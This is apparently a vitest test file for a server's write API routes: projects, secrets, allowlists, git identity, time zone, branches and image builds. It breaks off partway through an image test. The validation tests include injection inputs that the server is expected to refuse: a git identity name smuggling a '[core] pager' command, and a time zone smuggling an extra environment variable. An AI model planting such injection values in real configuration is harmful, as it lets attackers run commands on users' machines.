import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest'
import fs from 'node:fs/promises'
import path from 'node:path'
import { createHash, randomUUID } from 'node:crypto'
import { createTempDataDir, cleanupTempDir } from '@yaac/test-utils/setup'
import { buildApp, buildMamaRelayApp, delegateApp } from '@yaac/server/main/server'
import { git } from '@yaac/test-utils/git'
import { getProjectsDir, projectDir, claudeDir, codexDir, repoDir } from '@yaac/shared/project-paths'
import { cloneRepo } from '@yaac/server/domain/git'
import { credentialOwnerKey } from '@yaac/server/domain/auth'
import { addHttpsCredential, listCredentialSummaries } from '@yaac/server/domain/auth/git-credentials'
import { assignRepoCredential } from '@yaac/server/domain/repos/credentials'
import { MAX_ICON_BYTES } from '@yaac/server/domain/projects/icon'
import { getToolCredential, setToolCredential } from '@yaac/server/db/tool-credential-store'
import { seeTailnetUser, setUserRole } from '@yaac/server/db/user-store'
import { getProjectWorkspaceRows, recordWorkspaceCreated, recordWorkspaceStopped } from '@yaac/server/db/workspace-store'
import { getProjectRow } from '@yaac/server/db/project-store'
import { getRepo, linkProjectRepo } from '@yaac/server/db/repo-store'
import { repos } from '@yaac/server/db/schema'
import { eq } from 'drizzle-orm'
import { insertSession } from '@yaac/server/db/session-store'
import { recordConversations } from '@yaac/server/db/conversation-store'
import { listWorkspaceGroups } from '@yaac/server/domain/workspaces/groups'
import { getQueuedWorkspaceRow, listQueuedWorkspaceRows } from '@yaac/server/db/queued-workspace-store'
import { setDraftWorkspaceTitle } from '@yaac/server/db/draft-workspace-store'
import { listDraftWorkspaces } from '@yaac/server/domain/workspaces/drafts'
import { MAX_TITLE_LENGTH } from '@yaac/shared/titles'
import { closeDb, getDb } from '@yaac/server/db/client'
import { BUILT_IN_USER_ID } from '@yaac/server/db/user-store'
import type * as sessionCreateModule from '@yaac/server/domain/workspaces/create'
import type * as projectAddModule from '@yaac/server/domain/projects/add'
import type * as sessionDeleteModule from '@yaac/server/domain/workspaces/stop'
import type * as projectRemoveModule from '@yaac/server/domain/workspaces/project-teardown'
import type * as gitModule from '@yaac/server/domain/git'
import type * as sessionsModule from '@yaac/server/domain/workspaces/sessions'
import { STOCK_IMAGE_ID, type ClaudeOAuthBundle, type Delegate, type ImageBuild, type ImageBuildStatus, type ImageSummary } from '@yaac/shared/types'
import type { ImageBuildOutcome, ImageBuildRequest } from '@yaac/server/drivers/contract'
import { _imageBuildsSettledForTests, _resetImageBuildsForTests } from '@yaac/server/domain/images/builds'
import { ServerError } from '@yaac/shared/errors'
import { asTailnet, makeTestApiClient } from '@yaac/test-utils/api'
import { workspaceDriver } from '@yaac/server/drivers/driver'
import { recordTestProject, DEMO_PROJECT_ID } from '@yaac/test-utils/project-fixture'

vi.mock('@yaac/server/domain/workspaces/create', async () => {
  const actual = await vi.importActual<typeof sessionCreateModule>('@yaac/server/domain/workspaces/create')
  return {
    ...actual,
    createWorkspace: vi.fn(),
  }
})

vi.mock('@yaac/server/domain/workspaces/stop', () => ({
  stopWorkspace: vi.fn(),
} satisfies Partial<typeof sessionDeleteModule>))

vi.mock('@yaac/server/domain/projects/add', async () => {
  const actual = await vi.importActual<typeof projectAddModule>('@yaac/server/domain/projects/add')
  return {
    ...actual,
    addProject: vi.fn(),
  }
})

// A push probe reaches the remote, so it answers nothing here.
vi.mock('@yaac/server/domain/git', async (importOriginal) => ({
  ...await importOriginal<typeof gitModule>(),
  probePushAccess: vi.fn(() => Promise.resolve(null)),
}))

// Opening a session needs a running workspace; a case that wants one to
// open says so, and the rest open for real (and fail on an empty server).
vi.mock('@yaac/server/domain/workspaces/sessions', async (importOriginal) => {
  const actual = await importOriginal<typeof sessionsModule>()
  return { ...actual, openSession: vi.fn(actual.openSession) }
})

vi.mock('@yaac/server/domain/workspaces/project-teardown', async (importOriginal) => ({
  ...await importOriginal<typeof projectRemoveModule>(),
  removeProject: vi.fn(),
}))

import { createWorkspace } from '@yaac/server/domain/workspaces/create'
import { openSession } from '@yaac/server/domain/workspaces/sessions'
import { probePushAccess } from '@yaac/server/domain/git'
import { stopWorkspace } from '@yaac/server/domain/workspaces/stop'
import { addProject } from '@yaac/server/domain/projects/add'
import { removeProject } from '@yaac/server/domain/workspaces/project-teardown'
import { registerProvisioning, failProvisioning, listProvisioning, clearAllProvisioningForTests } from '@yaac/server/domain/workspaces/provisioning'
import { authAgentHub } from '@yaac/server/domain/auth/tool-login'
import { startFakeVendorOAuth } from '@yaac/test-utils/fake-vendor-oauth'

/** The caller of every user-caused write here. */
const local = { kind: 'local', userId: BUILT_IN_USER_ID } as const

const mockCreateWorkspace = vi.mocked(createWorkspace)
const mockDeleteSession = vi.mocked(stopWorkspace)
const mockAddProject = vi.mocked(addProject)
const mockRemoveProject = vi.mocked(removeProject)

const SAMPLE_BUNDLE: ClaudeOAuthBundle = {
  accessToken: 'sk-ant-oat01-real',
  refreshToken: 'sk-ant-ort01-real',
  expiresAt: 9999999999999,
  scopes: ['user:inference'],
}

// For payloads the typed RPC client would reject (missing fields, malformed
// JSON, out-of-enum values).
function rawInit(init: RequestInit = {}): RequestInit {
  const headers = new Headers(init.headers ?? {})
  if (init.body !== undefined) headers.set('content-type', 'application/json')
  return { ...init, headers }
}

/** Every test starts with this project recorded; requests name it by id or name. */
const DEMO = DEMO_PROJECT_ID
/** The session a create's mock reports opening. */
const SESSION = '44444444-4444-4444-8444-444444444444'
const WEB = '0b0b0b0b-0000-4000-8000-000000000001'

/** A project with one repo, which carries its id (`recordTestProject`). */
async function writeProject(id: string, remoteUrl = 'https://example.com/foo', name = 'demo'): Promise<void> {
  await recordTestProject(id, { remoteUrl, name })
}

/** Point a repo at another remote. */
async function setRemote(repoId: string, remoteUrl: string): Promise<void> {
  await (await getDb()).update(repos).set({ remoteUrl }).where(eq(repos.id, repoId))
}

describe('write routes', () => {
  let tmpDir: string

  beforeEach(async () => {
    tmpDir = await createTempDataDir()
    vi.resetAllMocks()
    clearAllProvisioningForTests()
    await writeProject(DEMO)
  })

  afterEach(async () => {
    await closeDb()
    await cleanupTempDir(tmpDir)
  })

  describe('POST /project/add', () => {
    it('rejects requests with no body', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/project/add', rawInit({ method: 'POST' }))
      expect(res.status).toBe(400)
    })

    // A credential is optional for a fork or read-only add, so its absence
    // is addProject's to refuse (see below), not the schema's.
    it('rejects requests missing the remoteUrl', async () => {
      const app = buildApp({ buildId: 'test' })
      for (const body of [{ gitCredentialId: '00000000-0000-4000-8000-000000000001' }, {}]) {
        const res = await app.request('/api/project/add', rawInit({
          method: 'POST',
          body: JSON.stringify(body),
        }))
        expect(res.status).toBe(400)
      }
    })

    it('delegates to addProject and returns 200 on success', async () => {
      mockAddProject.mockResolvedValue({
        project: { id: DEMO, name: 'foo', addedAt: 'now' },
        repoId: DEMO,
        knownHostsEntry: null,
        allowedHost: null,
      })
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const id = '00000000-0000-4000-8000-000000000001'
      const res = await client.project.add.$post({ json: { remoteUrl: 'x/foo', gitCredentialId: id } })
      expect(res.status).toBe(200)
      expect(mockAddProject).toHaveBeenCalledWith({ remoteUrl: 'x/foo', credentialId: id }, BUILT_IN_USER_ID, undefined)

      // The id a client picks to follow the add reaches addProject, and so
      // do a fork or read-only add with no credential, an upstream, and an
      // add around a repo by id (docs/repo-forks.md).
      await client.project.add.$post({ json: { remoteUrl: 'x/foo', gitCredentialId: id, projectId: DEMO } })
      expect(mockAddProject).toHaveBeenLastCalledWith({ remoteUrl: 'x/foo', credentialId: id }, BUILT_IN_USER_ID, DEMO)
      const upstream = { remoteUrl: 'https://github.com/up/foo.git' }
      await client.project.add.$post({ json: { remoteUrl: 'x/foo', fork: true, readOnly: false, upstream } })
      expect(mockAddProject).toHaveBeenLastCalledWith({ remoteUrl: 'x/foo', fork: true, readOnly: false, upstream }, BUILT_IN_USER_ID, undefined)
      await client.project.add.$post({ json: { repoId: id } })
      expect(mockAddProject).toHaveBeenLastCalledWith({ repoId: id }, BUILT_IN_USER_ID, undefined)
    })
  })

  describe('DELETE /project/:projectId', () => {
    it('delegates to removeProject and returns 204', async () => {
      mockRemoveProject.mockResolvedValue(undefined)
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.project[':projectId'].$delete({ param: { projectId: DEMO } })
      expect(res.status).toBe(204)
      expect(mockRemoveProject).toHaveBeenCalledWith(local, DEMO)
    })
  })

  describe('PUT /project/order', () => {
    it('places the caller\'s projects, unplaced ones last, and leaves others\' alone', async () => {
      const [b, c, theirs] = ['b', 'c', 'd'].map((n) => `0b0b0b0b-0000-4000-8000-00000000000${n}`)
      const bob = await seeTailnetUser('bob@example.com', 'bob')
      for (const [id, addedAt, owner] of [[b, '2026-01-02', BUILT_IN_USER_ID], [c, '2026-01-03', BUILT_IN_USER_ID], [theirs, '2026-01-04', bob]]) {
        await recordTestProject(id, { name: id, remoteUrl: 'https://example.com/x', addedAt, owner: owner })
      }
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const listed = async (): Promise<string[]> => (await (await client.project.list.$get()).json()).map((p) => p.id)
      expect(await listed()).toEqual([DEMO, b, c, theirs])

      expect((await client.project.order.$put({ json: { projectIds: [theirs, c, DEMO] } })).status).toBe(204)
      expect(await listed()).toEqual([c, DEMO, b, theirs])

      expect((await client.project.order.$put({ json: { projectIds: ['not-a-uuid'] } })).status).toBe(400)
    })
  })

  describe('project config routes', () => {
    it('sets each launch setting on its own route, answering them all, and refuses a bad value', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const project = client.project[':projectId']
      const param = { projectId: DEMO }
      const ports = [{ containerPort: 3000, hostPortStart: 13000 }]

      expect(await (await project['port-forwards'].$put({ param, json: { ports } })).json())
        .toEqual({ portForwards: ports, cacheVolumes: {}, npmCache: true })
      await project['cache-volumes'].$put({ param, json: { volumes: { pip: '/home/yaac/.cache/pip' } } })
      expect(await (await project['npm-cache'].$put({ param, json: { enabled: false } })).json()).toEqual({
        portForwards: ports, cacheVolumes: { pip: '/home/yaac/.cache/pip' }, npmCache: false,
      })
      expect(await getProjectRow(DEMO)).toMatchObject({ portForwards: ports, npmCache: false })

      const bad = await project['port-forwards'].$put({ param, json: { ports: [{ containerPort: 10300, hostPortStart: 1 }] } })
      expect(bad.status).toBe(400)
      expect(((await bad.json()) as unknown as { error: { message: string } }).error.message).toMatch(/10300 is reserved/)
      expect((await project['cache-volumes'].$put({ param, json: { volumes: { '..': '/x' } } })).status).toBe(400)
      expect((await getProjectRow(DEMO))?.portForwards).toEqual(ports)
    })
  })

  describe('PUT /project/:projectId/init-workflows', () => {
    it('makes exactly the named workflows the init workflows, refusing a body without the list or an unknown name', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      for (const name of ['web-init', 'lint']) {
        await client.workflow.create.$post({ json: { project: DEMO, name, steps: { a: { run: 'true' } } } })
      }
      const put = client.project[':projectId']['init-workflows'].$put
      const set = await put({ param: { projectId: DEMO }, json: { workflows: ['web-init'] } })
      expect(((await set.json()) as Array<{ name: string; init: boolean }>).map((w) => [w.name, w.init])).toEqual([['web-init', true]])
      expect((await put({ param: { projectId: DEMO }, json: { workflows: ['nope'] } })).status).toBe(404)
      const raw = await buildApp({ buildId: 'test' }).request(`/api/project/${DEMO}/init-workflows`, rawInit({ method: 'PUT', body: '{}' }))
      expect(raw.status).toBe(400)
      expect(await (await put({ param: { projectId: DEMO }, json: { workflows: [] } })).json()).toEqual([])
    })
  })

  describe('project env routes', () => {
    it('round-trips a plain variable and never gives a secret back', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))

      await client.project[':projectId'].env.$put({
        param: { projectId: DEMO },
        json: { name: 'NODE_ENV', value: 'development' },
      })
      await client.project[':projectId'].env.$put({
        param: { projectId: DEMO },
        json: {
          name: 'API_KEY',
          value: 'sekrit',
          secret: true,
          rule: { hosts: ['api.example.com'], header: 'x-api-key' },
        },
      })

      const { vars } = await (await client.project[':projectId'].env.$get({ param: { projectId: DEMO } })).json()
      expect(vars).toEqual([
        expect.objectContaining({ name: 'API_KEY', secret: true, hasValue: true }),
        expect.objectContaining({ name: 'NODE_ENV', value: 'development', secret: false }),
      ])
      // Write-only: the value is never returned.
      expect(JSON.stringify(vars)).not.toContain('sekrit')
    })

    it('surfaces a rule the proxy could not act on as VALIDATION', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/project/demo/env', rawInit({
        method: 'PUT',
        body: JSON.stringify({ name: 'K', value: 'v', secret: true, rule: { hosts: [] } }),
      }))
      expect(res.status).toBe(400)
    })

    it('deletes by id, and 404s for one the project does not have', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const saved = await (await client.project[':projectId'].env.$put({
        param: { projectId: DEMO },
        json: { name: 'A', value: '1' },
      })).json()

      expect((await client.project[':projectId'].env[':id'].$delete({
        param: { projectId: DEMO, id: '00000000-0000-4000-8000-000000000000' },
      })).status).toBe(404)

      expect((await client.project[':projectId'].env[':id'].$delete({
        param: { projectId: DEMO, id: saved.var.id },
      })).status).toBe(204)
      expect((await (await client.project[':projectId'].env.$get({
        param: { projectId: DEMO },
      })).json()).vars).toEqual([])
    })
  })

  describe('project allowlist routes', () => {
    it('round-trips the allowlist beside the defaults, and refuses a host with a path', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const put = await client.project[':projectId'].allowlist.$put({
        param: { projectId: DEMO },
        json: { hosts: ['*.CDN.example.com'], defaults: false },
      })
      expect(await put.json()).toEqual({
        allowlist: { hosts: ['*.cdn.example.com'], defaults: false },
        leavesOut: [{ host: 'api.anthropic.com', label: 'Anthropic API' }, { host: 'github.com', label: 'GitHub' }],
      })

      const got = await (await client.project[':projectId'].allowlist.$get({ param: { projectId: DEMO } })).json()
      expect(got.allowlist).toEqual({ hosts: ['*.cdn.example.com'], defaults: false })
      expect(got.defaultHosts).toContain('api.anthropic.com')

      expect((await client.project[':projectId'].allowlist.$put({
        param: { projectId: DEMO },
        json: { hosts: ['example.com/x'], defaults: true },
      })).status).toBe(400)
    })
  })

  describe('GET/PUT /config/git-identity', () => {
    it('is null until set, then round-trips', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      expect((await (await client.config['git-identity'].$get()).json()).identity).toBeNull()

      const saved = await (await client.config['git-identity'].$put({
        json: { name: '  Ada Lovelace ', email: ' ada@example.com ' },
      })).json()
      expect(saved.identity).toEqual({ name: 'Ada Lovelace', email: 'ada@example.com' })
      expect((await (await client.config['git-identity'].$get()).json()).identity)
        .toEqual({ name: 'Ada Lovelace', email: 'ada@example.com' })
    })

    it('refuses a half-identity, a non-address, a control character or an overlong value', async () => {
      // git refuses to commit with a name but no email.
      const app = buildApp({ buildId: 'test' })
      for (const body of [
        { name: 'Ada', email: '' },
        { name: '   ', email: 'ada@example.com' },
        { name: 'Ada', email: 'not-an-address' },
        { name: 'Ada\n[core]\n\tpager = touch /tmp/x', email: 'ada@example.com' },
        { name: 'Ada', email: 'ada@example.com\u0000' },
        { name: 'A'.repeat(257), email: 'ada@example.com' },
      ]) {
        const res = await app.request('/api/config/git-identity', rawInit({
          method: 'PUT',
          body: JSON.stringify(body),
        }))
        expect(res.status).toBe(400)
      }
    })
  })

  describe('custom endpoint routes', () => {
    it('stores an endpoint, signs a tool in with it, edits it and deletes it, signing that tool out', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const models = [{ id: 'gpt-oss', efforts: { levels: ['low' as const, 'high' as const], default: 'high' as const } }]
      const { id } = await (await client.auth.endpoints.$post({ json: { name: 'box', baseUrl: 'https://box/v1', models } })).json()
      expect((await client.auth[':tool'].$put({
        param: { tool: 'pi' }, json: { kind: 'api-key', apiKey: '', provider: 'custom', endpointId: id },
      })).status).toBe(204)
      const listed = await (await client.auth.list.$get()).json()
      expect(listed.customEndpoints).toEqual([{ id, name: 'box', baseUrl: 'https://box/v1', keyPreview: '', models, tools: ['pi'] }])
      expect(listed.toolAuth.find((t) => t.tool === 'pi')).toMatchObject({
        endpoint: { id, name: 'box' },
        models: [{ id: 'custom/gpt-oss', efforts: { levels: ['low', 'high'], default: 'high' } }],
        defaultModel: 'custom/gpt-oss',
      })

      expect((await client.auth.endpoints[':id'].$patch({ param: { id }, json: { name: 'renamed', apiKey: 'sk-new' } })).status).toBe(204)
      expect((await (await client.auth.list.$get()).json()).customEndpoints).toMatchObject([{ name: 'renamed', keyPreview: '***-new' }])
      // A model list the schema refuses never reaches the store.
      const app = buildApp({ buildId: 'test' })
      const refused = await app.request(`/api/auth/endpoints/${id}`, rawInit({
        method: 'PATCH', body: JSON.stringify({ models: [{ id: 'm', efforts: { levels: ['low'], default: 'max' } }] }),
      }))
      expect(refused.status).toBe(400)

      expect((await client.auth.endpoints[':id'].$delete({ param: { id } })).status).toBe(204)
      const after = await (await client.auth.list.$get()).json()
      expect(after.customEndpoints).toEqual([])
      expect(after.toolAuth.find((t) => t.tool === 'pi')).toBeUndefined()
      expect((await client.auth.endpoints[':id'].$delete({ param: { id } })).status).toBe(404)
    })
  })

  describe('GET/PUT /config/time-zone', () => {
    it('takes device reports until the user pins a zone, then ignores them until unpinned', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const put = async (json: { timeZone: string; pinned?: boolean }): Promise<unknown> =>
        (await client.config['time-zone'].$put({ json })).json()
      expect(await (await client.config['time-zone'].$get()).json())
        .toEqual({ timeZone: null, pinned: false })

      expect(await put({ timeZone: 'America/New_York' }))
        .toEqual({ timeZone: 'America/New_York', pinned: false })
      expect(await put({ timeZone: 'Europe/Paris', pinned: true }))
        .toEqual({ timeZone: 'Europe/Paris', pinned: true })
      expect(await put({ timeZone: 'Asia/Tokyo' }))
        .toEqual({ timeZone: 'Europe/Paris', pinned: true })
      expect(await put({ timeZone: 'Asia/Tokyo', pinned: false }))
        .toEqual({ timeZone: 'Asia/Tokyo', pinned: false })
    })

    it('refuses anything but an IANA zone name', async () => {
      // The value lands in a workspace's `TZ`.
      const app = buildApp({ buildId: 'test' })
      for (const timeZone of ['Mars/Olympus', '+05:00', 'UTC\nFOO=1', 'A'.repeat(65), '']) {
        const res = await app.request('/api/config/time-zone', rawInit({
          method: 'PUT',
          body: JSON.stringify({ timeZone }),
        }))
        expect(res.status).toBe(400)
      }
    })
  })

  describe('repo branches routes', () => {
    // A real repo behind the project's: source with main + develop, cloned
    // to its main clone so origin/* remote-tracking refs exist.
    async function writeProjectWithRepo(projectId: string): Promise<string> {
      const sourceRepo = path.join(getProjectsDir(), `${projectId}-source`)
      // The row's remote is what a refresh fetches, so it names the source.
      await setRemote(projectId, sourceRepo)
      await fs.mkdir(sourceRepo, { recursive: true })
      await git(sourceRepo, ['init', '-b', 'main'])
      await git(sourceRepo, ['config', 'user.email', 't@t.co'])
      await git(sourceRepo, ['config', 'user.name', 'T'])
      await fs.writeFile(path.join(sourceRepo, 'a.txt'), 'a\n')
      await git(sourceRepo, ['add', '.'])
      await git(sourceRepo, ['commit', '-m', 'initial'])
      await git(sourceRepo, ['branch', 'develop'])
      await cloneRepo(sourceRepo, repoDir(projectId), null)
      return sourceRepo
    }

    it('GET /repo/:repoId/branches lists branches with the default branch', async () => {
      await writeProjectWithRepo(DEMO)
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.repo[':repoId'].branches.$get({ param: { repoId: DEMO }, query: {} })
      expect(res.status).toBe(200)
      const body = await res.json()
      expect(body.branches).toContain('main')
      expect(body.branches).toContain('develop')
      expect(body.defaultBranch).toBe('main')
    })

    it('GET /repo/:repoId/branches?refresh=1 fetches new branches first', async () => {
      const sourceRepo = await writeProjectWithRepo(DEMO)
      await git(sourceRepo, ['branch', 'feature/late'])
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.repo[':repoId'].branches.$get({
        param: { repoId: DEMO },
        query: { refresh: '1' },
      })
      expect(res.status).toBe(200)
      expect((await res.json()).branches).toContain('feature/late')
    })

    it('GET returns 404 for an unknown repo', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.repo[':repoId'].branches.$get({ param: { repoId: 'nope' }, query: {} })
      expect(res.status).toBe(404)
    })
  })

  // docs/image-builds.md. The builds run for real in `#domain/images`; the
  // driver's registry lookup and builder are spied on, so each build is a
  // request the test settles.
  describe('image routes', () => {
    const LAYERED = 'ARG BASE_IMAGE\nFROM ${BASE_IMAGE}\nRUN echo hi\n'
    /** Build requests the driver got, oldest first, each settled by the test. */
    let builds: Array<{ request: ImageBuildRequest; settle: (outcome: ImageBuildOutcome) => void }>
    let spies: Array<{ mockRestore: () => void }>

    beforeEach(() => {
      builds = []
      const driver = workspaceDriver()
      spies = [
        // The registry never has a project's or user's layer.
        vi.spyOn(driver, 'missingImageLayers').mockImplementation((chain) =>
          Promise.resolve(chain.layers.map((l) => l.name).filter((n) => n === 'project' || n === 'user'))),
        // A build prints a step and waits for the test, or ends when cancelled.
        vi.spyOn(driver, 'buildImageLayers').mockImplementation((request) => new Promise((settle) => {
          request.onLayerStart(request.layers[0])
          request.onLine(request.layers[0], '#5 [1/1] RUN echo hi')
          request.signal.addEventListener('abort', () => { settle({ ok: false, error: 'cancelled', blockedHosts: [] }) })
          builds.push({ request, settle })
        })),
      ]
    })

    afterEach(async () => {
      // A cancelled build still records how it ended; let it, before the
      // database closes under it.
      await _imageBuildsSettledForTests()
      _resetImageBuildsForTests()
      for (const spy of spies) spy.mockRestore()
    })

    async function nextBuild(): Promise<(typeof builds)[number]> {
      await vi.waitFor(() => { expect(builds.length).toBeGreaterThan(0) })
      return builds.shift()!
    }

    /** Resolves once the image's newest build has `status`. */
    async function newestBuild(client: ReturnType<typeof makeTestApiClient>, imageId: string, status: ImageBuildStatus): Promise<ImageBuild> {
      return vi.waitFor(async () => {
        const [newest] = await (await client.image.builds.$get({ query: { imageId } })).json()
        expect(newest?.status).toBe(status)
        return newest
      })
    }

    /** Create a project image of DEMO and let its first build finish. */
    async function createImage(client: ReturnType<typeof makeTestApiClient>, name: string, dockerfile = 'FROM ubuntu:24.04\n'): Promise<string> {
      const res = await client.image.project[':projectId'].$post({ param: { projectId: DEMO }, json: { name, dockerfile, files: {} } })
      expect(res.status).toBe(201)
      const { id } = await res.json()
      ;(await nextBuild()).settle({ ok: true, blockedHosts: [] })
      await newestBuild(client, id, 'succeeded')
      return id
    }

    it("refuses the owner's delegate every image route: the user image, project images, builds and allow-host", async () => {
      const owner = makeTestApiClient(buildApp({ buildId: 'test' }))
      const id = await createImage(owner, 'web')
      const [build] = await (await owner.image.builds.$get({ query: { imageId: id } })).json()
      expect((await owner.image.user.$put({ json: { dockerfile: LAYERED } })).status).toBe(200)
      // That save builds the owner's user layer; the delegate starts none.
      ;(await nextBuild()).settle({ ok: true, blockedHosts: [] })
      const delegate: Delegate = {
        kind: 'delegate', userId: BUILT_IN_USER_ID, login: null, projectId: DEMO, ceiling: 'bypass',
        via: { kind: 'workspace', id: 'agent-ws', label: 'workspace agent-ws' },
      }
      const app = delegateApp(() => Promise.resolve(delegate), { buildId: 'test' })
      const send = async (method: string, url: string, body?: unknown): Promise<Response> => app.request(url, {
        method, ...(body === undefined ? {} : { headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) }),
      })
      for (const [method, url, body] of [
        // Its user's own: it tops every project they own, not just this one.
        ['GET', '/api/image/user'],
        ['PUT', '/api/image/user', { dockerfile: LAYERED }],
        ['POST', '/api/image/user/files', { content: 'x' }],
        // What every future workspace of the project launches.
        ['POST', `/api/image/project/${DEMO}`, { name: 'api', dockerfile: 'FROM x' }],
        ['PUT', `/api/image/${id}`, { dockerfile: 'FROM y' }],
        ['PUT', `/api/image/project/${DEMO}/default`, { imageId: id }],
        ['DELETE', `/api/image/${id}`],
        // Widens the project's egress allowlist.
        ['POST', `/api/image/builds/${build.id}/allow-host`, { host: 'quay.io' }],
        ['POST', `/api/image/builds/${build.id}/retry`, {}],
        ['POST', `/api/image/${id}/builds`, {}],
      ] as const) {
        const res = await send(method, url, body)
        expect(res.status, `${method} ${url}: ${await res.text()}`).toBe(403)
      }
      expect(builds).toEqual([])
      const list = await (await owner.image.project[':projectId'].$get({ param: { projectId: DEMO } })).json()
      expect(list.map((i) => i.name)).toEqual(['yaac', 'web'])
    })

    it('creates a project image beside the stock one, builds it at once with its files, and refuses a bad or taken name', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const project = client.image.project[':projectId']
      const upload = await project.files.$post({ param: { projectId: DEMO }, json: { content: 'hello' } })
      const file = await upload.json()
      expect(file).toEqual({ sha256: createHash('sha256').update('hello').digest('hex'), size: 5 })

      // Named by the project's name as well as its id.
      const res = await project.$post({ param: { projectId: 'demo' }, json: { name: 'web', dockerfile: 'FROM ubuntu\nCOPY a.txt /a\n', files: { 'a.txt': file } } })
      expect(res.status).toBe(201)
      const web = await res.json()
      expect(web).toMatchObject({ name: 'web', scope: 'project', isDefault: false, currentRevision: { number: 1 } })
      expect(web.builds).toEqual([expect.objectContaining({ imageId: web.id, layer: 'project', reason: 'save', revisionNumber: 1 })])

      // The build gets the revision's Dockerfile and its files as its context.
      const { request, settle } = await nextBuild()
      expect(request.spec.layers).toEqual([expect.objectContaining({ layer: 'project', dockerfile: 'FROM ubuntu\nCOPY a.txt /a\n' })])
      expect(await fs.readFile(path.join(request.spec.layers[0].contextDir, 'a.txt'), 'utf8')).toBe('hello')
      settle({ ok: true, blockedHosts: [] })
      await vi.waitFor(async () => {
        const list = await (await project.$get({ param: { projectId: DEMO } })).json()
        expect(list.map((i) => [i.id, i.name, i.isDefault, i.state])).toEqual([
          [STOCK_IMAGE_ID, 'yaac', true, 'ready'], [web.id, 'web', false, 'ready'],
        ])
      })

      for (const name of ['Web', 'yaac']) {
        expect((await project.$post({ param: { projectId: DEMO }, json: { name, dockerfile: 'FROM x' } })).status).toBe(400)
      }
      expect((await project.$post({ param: { projectId: DEMO }, json: { name: 'web', dockerfile: 'FROM x' } })).status).toBe(409)
      expect((await project.$post({ param: { projectId: DEMO }, json: { name: 'api', dockerfile: '' } })).status).toBe(400)
      expect((await project.$get({ param: { projectId: 'nope' } })).status).toBe(404)
      expect(builds).toEqual([])
    })

    it('saves an image as revisions, reads their files back, restores an old one and deletes it, cancelling its build', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const id = await createImage(client, 'web', 'FROM ubuntu:22.04\n')
      const image = client.image[':imageId']
      const text = await (await image.files.$post({ param: { imageId: id }, json: { content: 'hello' } })).json()
      const bytes = Buffer.from([0, 1, 2, 255])
      const binary = await (await image.files.$post({ param: { imageId: id }, json: { contentBase64: bytes.toString('base64') } })).json()
      expect(binary.size).toBe(4)
      expect((await image.files.$post({ param: { imageId: id }, json: { content: 'x', contentBase64: 'eA==' } })).status).toBe(400)

      const v2 = { dockerfile: 'FROM ubuntu:24.04\n', files: { 'a.txt': text, 'bin/x': binary }, note: 'newer base' }
      const saved = await image.$put({ param: { imageId: id }, json: v2 })
      expect(await saved.json()).toMatchObject({ changed: true, revision: { number: 2, note: 'newer base', missingFiles: [] } })
      ;(await nextBuild()).settle({ ok: true, blockedHosts: [] })
      await newestBuild(client, id, 'succeeded')
      // The same content again makes no revision and builds nothing.
      expect(await (await image.$put({ param: { imageId: id }, json: v2 })).json()).toMatchObject({ changed: false, revision: { number: 2 } })
      // A file must be uploaded before a save names it.
      expect((await image.$put({ param: { imageId: id }, json: { dockerfile: 'FROM x', files: { b: { sha256: 'f'.repeat(64), size: 1 } } } })).status).toBe(400)

      const detail = await (await image.$get({ param: { imageId: id } })).json()
      expect(detail).toMatchObject({
        image: { currentRevision: { number: 2 }, lastBuiltRevision: { number: 2 }, state: 'ready' },
        revision: { dockerfile: 'FROM ubuntu:24.04\n', buildStatus: 'succeeded' },
      })
      const revisions = await (await image.revisions.$get({ param: { imageId: id } })).json()
      expect(revisions.map((r) => r.number)).toEqual([2, 1])
      const file = image.revisions[':revisionId'].file
      const read = async (rel: string): Promise<Response> => file.$get({ param: { imageId: id, revisionId: revisions[0].id }, query: { path: rel } })
      expect(await (await read('a.txt')).json()).toEqual({ binary: false, content: 'hello' })
      expect(await (await read('bin/x')).json()).toEqual({ binary: true, contentBase64: bytes.toString('base64') })
      expect((await read('nope')).status).toBe(404)

      const restore = image.revisions[':revisionId'].restore
      const restored = await restore.$post({ param: { imageId: id, revisionId: revisions[1].id } })
      expect(await restored.json()).toMatchObject({
        changed: true, droppedFiles: [], revision: { number: 3, dockerfile: 'FROM ubuntu:22.04\n', note: 'restored revision 1' },
      })
      const restoreBuild = await nextBuild()

      expect((await image.$delete({ param: { imageId: id } })).status).toBe(204)
      expect((await image.$get({ param: { imageId: id } })).status).toBe(404)
      expect((await restore.$post({ param: { imageId: id, revisionId: revisions[1].id } })).status).toBe(404)
      // Its build was stopped with it.
      expect(restoreBuild.request.signal.aborted).toBe(true)
    })

    it('sets the project\'s default image and build cache age, refusing what it does not have', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const id = await createImage(client, 'web')
      const project = client.image.project[':projectId']
      const defaults = async (): Promise<string[]> =>
        (await (await project.$get({ param: { projectId: DEMO } })).json()).filter((i) => i.isDefault).map((i) => i.name)

      expect((await project.default.$put({ param: { projectId: DEMO }, json: { imageId: id } })).status).toBe(204)
      expect(await defaults()).toEqual(['web'])
      expect((await getProjectRow(DEMO))?.defaultImageId).toBe(id)
      expect((await project.default.$put({ param: { projectId: DEMO }, json: { imageId: randomUUID() } })).status).toBe(404)
      expect((await project.default.$put({ param: { projectId: DEMO }, json: { imageId: STOCK_IMAGE_ID } })).status).toBe(204)
